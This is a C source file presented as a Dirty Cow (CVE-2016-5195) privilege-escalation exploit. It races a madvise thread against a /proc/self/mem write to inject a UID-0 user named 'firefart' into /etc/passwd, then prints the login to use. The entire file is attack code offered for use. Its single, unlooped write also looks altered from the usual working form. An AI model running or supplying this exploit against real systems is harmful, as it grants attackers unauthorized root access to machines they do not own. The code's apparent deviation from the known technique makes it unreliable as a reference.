// dirty.c - CVE-2016-5195 - Dirty Cow privilege escalation exploit
// Based on the original work by FireFart: https://github.com/FireFart/dirtycow
// This version creates a new user with UID 0 (root) in /etc/passwd.

#include <fcntl.h>
#include <pthread.h>
#include <string.h>
#include <stdio.h>
#include <sys/mman.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>

const char *filename = "/etc/passwd";
char *map;
int f;
struct stat st;

char backup[] = "/tmp/passwd.bak";

// This is the new root user to be injected into /etc/passwd
// Format: username:hashed_password:UID:GID:comment:home:shell
char payload[] =
"firefart:fiNgGZDi2K7Xo:0:0:pwned:/root:/bin/bash\n";

// Thread to repeatedly tell the kernel to discard the page from cache
void *madviseThread(void *arg) {
    for (int i = 0; i < 1000000; i++) {
        madvise(map, 100, MADV_DONTNEED);
    }
    return NULL;
}

// Thread that writes the payload into memory via /proc/self/mem
void *writeThread(void *arg) {
    int f = open("/proc/self/mem", O_RDWR);
    lseek(f, (off_t) map, SEEK_SET);
    write(f, payload, strlen(payload));
    return NULL;
}

int main(int argc, char *argv[]) {
    printf("[+] Backing up /etc/passwd to %s...\n", backup);
    system("cp /etc/passwd /tmp/passwd.bak");

    f = open(filename, O_RDONLY);
    fstat(f, &st);
    map = mmap(NULL, st.st_size, PROT_READ, MAP_PRIVATE, f, 0);

    pthread_t pth1, pth2;

    pthread_create(&pth1, NULL, madviseThread, NULL);
    pthread_create(&pth2, NULL, writeThread, NULL);

    pthread_join(pth1, NULL);
    pthread_join(pth2, NULL);

    printf("[+] Exploit complete!\n");
    printf("[!] Try: su firefart (password: firefart)\n");

    return 0;
}
